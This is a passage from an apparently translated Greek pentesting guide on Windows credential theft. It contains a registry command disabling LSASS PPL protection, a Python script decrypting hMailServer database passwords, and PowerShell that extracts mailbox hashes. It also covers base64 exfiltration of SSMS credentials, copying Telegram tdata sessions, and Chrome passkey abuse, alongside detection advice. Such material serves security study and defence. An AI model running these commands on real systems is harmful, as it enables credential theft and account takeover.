reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* Το `DisableRestrictedAdmin=1` απενεργοποιεί το Restricted Admin για εισερχόμενες συνδέσεις RDP· **δεν** ενεργοποιεί το pass-the-hash μέσω αυτής της λειτουργίας. Η ορισμός της τιμής σε `0` επιτρέπει το Restricted Admin στον προορισμό, αλλά ο πελάτης πρέπει να ζητήσει το `/RestrictedAdmin` ή να χρησιμοποιεί μια πολιτική που απαιτεί Restricted Admin.<sup>[[14]](#references)</sup> Ένα hash από μόνο του δεν παρέχει δικαιώματα απομακρυσμένου διαχειριστή· δείτε τις [προϋποθέσεις ελέγχου ταυτότητας RDP](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* Το `LocalAccountTokenFilterPolicy=1` απενεργοποιεί το φιλτράρισμα διακριτικών UAC, ώστε οι τοπικοί διαχειριστές να λαμβάνουν απεριόριστα διακριτικά μέσω δικτύου.
* Το `DSRMAdminLogonBehavior=2` επιτρέπει στον διαχειριστή DSRM να συνδέεται ενώ ο DC είναι σε λειτουργία, παρέχοντας στους εισβολείς έναν ακόμη ενσωματωμένο λογαριασμό υψηλών προνομίων.
* Το `RunAsPPL=0` καταργεί τις προστασίες PPL του LSASS, καθιστώντας πανεύκολη την πρόσβαση στη μνήμη για εργαλεία εξαγωγής dump όπως το LalsDumper.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>Διαπιστευτήρια διαμόρφωσης hMailServer (μετά την παραβίαση)

Ελέγξτε τα ακριβή αρχεία διαμόρφωσης `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` και `C:\ProgramData\hMailServer\hMailServer.ini`, ανάλογα με τη διάταξη της εγκατάστασης. Μια αναγνώσιμη, μη κενή τιμή `[Security] AdministratorPassword=` είναι hash κωδικού πρόσβασης διαχείρισης του hMailServer· δεν αποτελεί ένδειξη κωδικού πρόσβασης διαχειριστή των Windows. Αν ανακτηθεί αυτό το διαπιστευτήριο, οποιαδήποτε μετάβαση σε λογαριασμό Windows προϋποθέτει ανεξάρτητη επαλήθευση της επαναχρησιμοποίησης του κωδικού πρόσβασης και των δικαιωμάτων σύνδεσης.

Για εγκαταστάσεις που χρησιμοποιούν βάση δεδομένων SQL CE, η ξεχωριστή τιμή `[Database] Password=` στο INI προστατεύει τη βάση δεδομένων. Σε παλαιότερες εγκαταστάσεις, αυτή η τιμή είναι κρυπτογραφημένη με Blowfish, χρησιμοποιώντας το στατικό κλειδί `THIS_KEY_IS_NOT_SECRET` και εναλλαγές ενδογένειας λέξεων 4 byte. Χρησιμοποιήστε τη δεκαεξαδική συμβολοσειρά από το INI με αυτό το απόσπασμα Python:<sup>[[2]](#references)</sup>

Πρώτα επιβεβαιώστε ότι ο τρέχων λογαριασμός μπορεί να διαβάσει **τόσο** το INI όσο και την αντίστοιχη βάση δεδομένων SQL CE `.sdf`. Ο κωδικός πρόσβασης του INI προστατεύει τη βάση δεδομένων· είναι διαφορετικός από τις κατακερματισμένες τιμές κωδικών πρόσβασης λογαριασμών γραμματοκιβωτίου που είναι αποθηκευμένες σε αυτήν. Επιθεωρήστε ή αναβαθμίστε ένα **αντίγραφο** μιας βάσης δεδομένων που χρησιμοποιείται· ποτέ το ενεργό αρχείο.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Με τον κωδικό πρόσβασης σε απλό κείμενο, αντιγράψτε τη βάση δεδομένων SQL CE για να αποφύγετε κλειδώματα αρχείων, φορτώστε τον πάροχο 32 bit και, αν χρειάζεται, αναβαθμίστε τη πριν από την αναζήτηση κατακερματισμένων τιμών:

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

Η στήλη `accountpassword` χρησιμοποιεί τη μορφή κατακερματισμού του hMailServer (λειτουργία hashcat `1421`). Ένας κωδικός πρόσβασης γραμματοκιβωτίου που έχει ανακτηθεί μέσω παραβίασης γίνεται μέσο μετάβασης σε χρήστη Windows μόνο αν ο ίδιος κωδικός χρησιμοποιείται ξανά από τοπικό λογαριασμό ή λογαριασμό τομέα και ο λογαριασμός αυτός διαθέτει τα απαιτούμενα δικαιώματα απομακρυσμένης σύνδεσης.

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>Υποκλοπή κλήσης επανάκλησης σύνδεσης LSA (LsaApLogonUserEx2)

Ορισμένα εργαλεία συλλέγουν **κωδικούς πρόσβασης σύνδεσης σε απλό κείμενο** , υποκλέπτοντας την κλήση επανάκλησης σύνδεσης LSA `LsaApLogonUserEx2`. Η ιδέα είναι η παγίδευση ή η περιτύλιξη της κλήσης επανάκλησης του πακέτου ελέγχου ταυτότητας, ώστε τα διαπιστευτήρια να συλλέγονται **κατά τη σύνδεση** (πριν από τον κατακερματισμό) και στη συνέχεια να εγγράφονται στον δίσκο ή να επιστρέφονται στον χειριστή. Αυτό υλοποιείται συνήθως ως βοηθητικό πρόγραμμα που εισάγεται στο LSA ή εγγράφεται σε αυτό και στη συνέχεια καταγράφει κάθε επιτυχημένο συμβάν διαδραστικής σύνδεσης ή σύνδεσης μέσω δικτύου, μαζί με το όνομα χρήστη, τον τομέα και τον κωδικό πρόσβασης.<sup>[[1]](#references)</sup>

Λειτουργικές σημειώσεις:
- Απαιτούνται δικαιώματα τοπικού διαχειριστή/SYSTEM για τη φόρτωση του βοηθητικού προγράμματος στη διαδρομή ελέγχου ταυτότητας.
- Τα διαπιστευτήρια συλλέγονται μόνο όταν πραγματοποιείται σύνδεση (διαδραστική σύνδεση, RDP, υπηρεσία ή σύνδεση μέσω δικτύου, ανάλογα με το σημείο υποκλοπής).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>Αποθηκευμένα διαπιστευτήρια σύνδεσης SSMS (sqlstudio.bin)

Το SQL Server Management Studio (SSMS) αποθηκεύει τις πληροφορίες αποθηκευμένων συνδέσεων σε ένα αρχείο `sqlstudio.bin` ανά χρήστη. Ειδικά εργαλεία εξαγωγής μπορούν να αναλύσουν το αρχείο και να ανακτήσουν αποθηκευμένα διαπιστευτήρια SQL. Σε κελύφη που επιστρέφουν μόνο την έξοδο εντολών, το αρχείο συχνά εξάγεται κωδικοποιώντας το σε Base64 και εκτυπώνοντάς το στην τυπική έξοδο.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

Από την πλευρά του χειριστή, αναδημιουργήστε το αρχείο και εκτελέστε το εργαλείο εξαγωγής τοπικά για να ανακτήσετε διαπιστευτήρια:

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Υποκλοπή συνεδρίας και cookie προγράμματος περιήγησης μέσω του Chrome DevTools Protocol

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Υποκλοπή συνεδρίας Telegram Desktop `tdata`

Το Telegram Desktop διατηρεί τις πληροφορίες εξουσιοδότησης και την κατάσταση του λογαριασμού του στον κατάλογο **`tdata`** . Μια αντιγραμμένη συνεδρία μπορεί να φορτωθεί με συμβατά εργαλεία για έλεγχο ταυτότητας χωρίς τον κωδικό πρόσβασης του λογαριασμού, όσο η εξουσιοδότηση παραμένει έγκυρη· αν είναι ενεργοποιημένη η κρυπτογράφηση τοπικών δεδομένων, το εργαλείο υποκλοπής χρειάζεται επίσης τον κωδικό πρόσβασης της. Μια πιστοποιημένη συνεδρία μπορεί στη συνέχεια να αποκαλύψει δεδομένα ταυτότητας, μεταδεδομένα συνομιλιών και συμμετοχών, μηνύματα και πολυμέσα προς λήψη.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>Ανακάλυψη και απόκτηση

Αναζητήστε τόσο εγκατεστημένες όσο και φορητές διατάξεις· τα ονόματα πακέτων του Microsoft Store ποικίλλουν, επομένως απαριθμήστε τους καταλόγους πακέτων που περιέχουν το `TelegramMessenge` και ελέγξτε τον υποκατάλογο `LocalCache\Roaming` τους.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

Αν αποτύχουν οι συνήθεις αναγνώσεις και το διακριτικό διεργασίας **περιλαμβάνει ήδη και έχει ενεργοποιημένο** το `SeBackupPrivilege`, η πρόσβαση με επίγνωση αντιγράφων ασφαλείας προσφέρει εναλλακτική· δεν αποκτά το προνόμιο ούτε ανυψώνει τη διεργασία. Το `CreateFileW` με `FILE_FLAG_BACKUP_SEMANTICS` μπορεί να ζητήσει σημασιολογία δημιουργίας/επαναφοράς αντιγράφων ασφαλείας και να παρακάμψει τους ελέγχους ασφάλειας αρχείων όταν υπάρχουν τα απαιτούμενα προνόμια του διακριτικού, αλλά η σημαία από μόνη της δεν υπερνικά ένα ασύμβατο κλείδωμα κοινής χρήσης.<sup>[[10]](#references)[[11]](#references)</sup>

Για ζωντανά κλειδωμένα αρχεία, δημιουργήστε/διαβάστε ένα **Volume Shadow Copy**· για αρχεία που αποκλείονται από ACL, το `robocopy /B` χρησιμοποιεί λειτουργία αντιγράφων ασφαλείας και παρακάμπτει τα ACL αρχείων και καταλόγων.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

Ένα implant που εξοικονομεί εύρος ζώνης μπορεί αρχικά να υποβάλει μόνο το ευρετήριο διαδρομών αρχείων, να λάβει ένα αναγνωριστικό στιγμιότυπου μαζί με τις διαδρομές που έχει ήδη αποθηκεύσει το C2 και να μεταφορτώσει μόνο τα αρχεία που λείπουν. Επομένως, οι μικρές σταδιακές μεταφορές μετά την αναδρομική απαρίθμηση του `tdata` μπορεί και πάλι να αποτελούν ένδειξη επιτυχούς κλοπής συνεδρίας.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>Ανίχνευση και περιορισμός

Συσχετίστε την αναδρομική πρόσβαση στο `tdata` από διεργασία που δεν ανήκει στο Telegram με την ενεργοποίηση του `SeBackupPrivilege`, ανοίγματα αρχείων με σημασιολογία αντιγράφων ασφαλείας, δραστηριότητα VSS ή θυγατρική διεργασία `robocopy.exe` που χρησιμοποιεί το `/B`. Αναζητήστε επίσης ταχεία απαρίθμηση τόσο του `%APPDATA%` όσο και του `%LOCALAPPDATA%\Packages`, ακολουθούμενη από εξερχόμενες συνδέσεις από την ίδια διεργασία. Μετά την παραβίαση, χρησιμοποιήστε τις **Ρυθμίσεις → Συσκευές** (ή τις **Απόρρητο και ασφάλεια → Ενεργές συνεδρίες**) για να τερματίσετε μη αναγνωρισμένες συνεδρίες· η ενεργοποίηση της επαλήθευσης δύο βημάτων από μόνη της δεν ανακαλεί μια εξουσιοδότηση που έχει ήδη κλαπεί.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Κλοπή διαπιστευτηρίων Passkey / WebAuthn από το Chrome στα Windows

Αν επιτευχθεί εκτέλεση κώδικα ως **ο χρήστης-θύμα** σε κεντρικό υπολογιστή Windows που χρησιμοποιεί **Chrome + συγχρονισμένα passkeys του Google Password Manager**, τα passkeys αποτελούν ενδιαφέροντα στόχο μετά την εκμετάλλευση, ακόμη και **χωρίς δικαιώματα διαχειριστή/SYSTEM**.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>Ενδιαφέροντα τοπικά τεχνουργήματα

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- Το **`Sync Data\LevelDB`** αποθηκεύει εγγραφές **`WebauthnCredentialSpecifics`** κωδικοποιημένες σε protobuf. Μια διεργασία του ίδιου χρήστη μπορεί να απαριθμήσει το **RP ID**, το **όνομα χρήστη**, το **αναγνωριστικό διαπιστευτηρίου** και το κρυπτογραφημένο υλικό ιδιωτικού κλειδιού για συγχρονισμένα passkeys.<sup>[[5]](#references)</sup>
- Το **`passkey_enclave_state`** αποθηκεύει την κατάσταση εγγραφής τοπικής συσκευής, όπως το **`wrapped_identity_private_key`** και το περιτυλιγμένο μυστικό που χρησιμοποιείται για την ανάκτηση συγχρονισμένων διαπιστευτηρίων.<sup>[[4]](#references)</sup>

Γρήγορη αρχική αξιολόγηση:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>Τα δεσμευμένα στο TPM blobs κλειδιών μπορούν και πάλι να αξιοποιηθούν ως τοπικό μαντείο υπογραφής

Αν το πρόγραμμα περιήγησης εξάγει ένα κλειδί ταυτότητας που υποστηρίζεται από TPM ως **`NCRYPT_OPAQUE_KEY_BLOB`** και αποθηκεύει αυτό το blob σε κατάσταση προσβάσιμη στον χρήστη, το κακόβουλο λογισμικό **δεν** χρειάζεται να εξαγάγει το ακατέργαστο ιδιωτικό κλειδί. Μπορεί απλώς να επανεισαγάγει το blob στο **ίδιο μηχάνημα** και να ζητήσει από το τοπικό TPM να υπογράψει δεδομένα που ελέγχει ο εισβολέας:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

Αυτό σημαίνει ότι **η δέσμευση σε υλικό αποτρέπει την εξαγωγή εκτός συσκευής, αλλά όχι τη χρήση από τον ίδιο χρήστη στο παραβιασμένο τελικό σημείο**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>Πρακτικοί τρόποι κατάχρησης

1. **Αναμετάδοση Pass-ta-key / ταυτότητας συσκευής**<sup>[[4]](#references)</sup>
   - Απαριθμήστε τα `WebauthnCredentialSpecifics` από το LevelDB του Chrome.
   - Ξεκινήστε μια σύνδεση με passkey και αποκτήστε μια νέα πρόκληση WebAuthn.
   - Χρησιμοποιήστε το κλεμμένο blob `wrapped_identity_private_key` στο TPM του θύματος για να υπογράψετε τη σύνδεση του αιτήματος προς τον cloud authenticator.
   - Προωθήστε την assertion που επιστράφηκε στο relying party.
   - Αυτό είναι ιδιαίτερα χρήσιμο όταν το RP δέχεται `userVerification=preferred` ή δεν απορρίπτει assertions με **`UV=0`**.
2. **Εκκρεμής παραβίαση κλειδιού UV**<sup>[[4]](#references)</sup>
   - Επιβάλετε νέα εγγραφή διαγράφοντας το `passkey_enclave_state` ή στέλνοντας μια έγκυρα υπογεγραμμένη ενέργεια `device/forget`.
   - Αν η διαδικασία εγγραφής αφήσει τη συσκευή σε κατάσταση **`uv_key_pending`**, καταχωρίστε ένα δημόσιο κλειδί UV που ελέγχεται από τον εισβολέα.
   - Αν ο πάροχος δεν επαληθεύει την προέλευση της attestation / του ασφαλούς υλικού για το νέο κλειδί UV, οι επόμενες υπογραφές από το κλειδί του εισβολέα αντιμετωπίζονται ως **`UV=1`**.
3. **Υποκλοπή ανάκτησης κύριου μυστικού / SDS**<sup>[[4]](#references)</sup>
   - Επιβάλετε ανάκτηση ή επανένταξη, ώστε το Chrome να ανακτήσει το κύριο μυστικό των συγχρονισμένων passkey.
   - Παρακολουθήστε για αναδημιουργία/τροποποίηση του `passkey_enclave_state` και, στη συνέχεια, αποτυπώστε τη μνήμη του Chrome όσο το απλό κείμενο **μυστικό τομέα ασφαλείας (SDS)** βρίσκεται στη μνήμη.
   - Χρησιμοποιήστε το SDS που ανακτήθηκε για να αποκρυπτογραφήσετε τα κρυπτογραφημένα πεδία σε κάθε εγγραφή `WebauthnCredentialSpecifics` και να ανακτήσετε φορητά ιδιωτικά κλειδιά WebAuthn.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>Ιδέες για DFIR / εντοπισμό

- Παρακολουθήστε τη **διαγραφή/αναδημιουργία** του `passkey_enclave_state`.<sup>[[4]](#references)</sup>
- Ειδοποιήστε για μη φυσιολογική πρόσβαση στο **`Sync Data\LevelDB`** του Chrome από διεργασίες που δεν είναι προγράμματα περιήγησης.
- Ειδοποιήστε για **αποτυπώματα μνήμης του Chrome** ή ύποπτη πρόσβαση στη μνήμη μεταξύ διεργασιών.
- Διερευνήστε επαναλαμβανόμενες προτροπές για το **PIN ανάκτησης του Google Password Manager** ή μη αναμενόμενη νέα εγγραφή.
- Να θυμάστε ότι το WebAuthn **`signCount`** συχνά δεν είναι χρήσιμο για συγχρονισμένα passkey, επειδή μπορεί να παραμένει σταθερό· έτσι, ο κλασικός εντοπισμός κλώνων είναι αναποτελεσματικός.
## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Unit 42 – Έρευνα σχετικά με χρόνια μη εντοπισμένων επιχειρήσεων που στοχεύουν τομείς υψηλής αξίας](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo: ηλεκτρονικό ψάρεμα μέσω μακροεντολής Word VBA μέσω SMTP → αποκρυπτογράφηση διαπιστευτηρίων hMailServer → Veeam CVE-2023-27532 με δικαιώματα SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – Μέσα στον Ink Dragon: αποκαλύπτοντας το δίκτυο αναμετάδοσης και τον εσωτερικό μηχανισμό μιας μυστικής επιθετικής επιχείρησης](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – Περάστε το passkey: Μια νέα επιφάνεια επίθεσης στον έλεγχο ταυτότητας χωρίς κωδικό πρόσβασης](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / αποθήκευση κλειδιών CNG](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Παραβίαση των Windows: Επιθέσεις σε συστήματα και δίκτυα της Microsoft](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Πώς λειτουργεί πραγματικά το αποθετήριο δεδομένων του Active Directory: Μια ματιά στο εσωτερικό του NTDS.dit (Μέρος 1)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - Απομακρυσμένη εξαγωγή κωδικών πρόσβασης από το Lsass](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Το Armored Likho διευρύνει το οπλοστάσιο κυβερνοκατασκοπείας του με το εργαλείο Still](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – Συνάρτηση CreateFileW και `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Λειτουργία δημιουργίας αντιγράφων ασφαλείας Robocopy `/B`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Συχνές ερωτήσεις του Telegram – τερματισμός ενεργών συνεδριών](https://telegram.org/faq)
- [14] [Microsoft Learn: Remote Credential Guard και Restricted Admin](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: Προστασία και διαχείριση διαπιστευτηρίων](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz - υποστηριζόμενες είσοδοι και γρήγορη εκκίνηση](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC and Covert: Νέα RAT βασισμένα στο HTTP/3 στοχεύουν κυβερνήσεις της Νοτιοανατολικής Ασίας](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
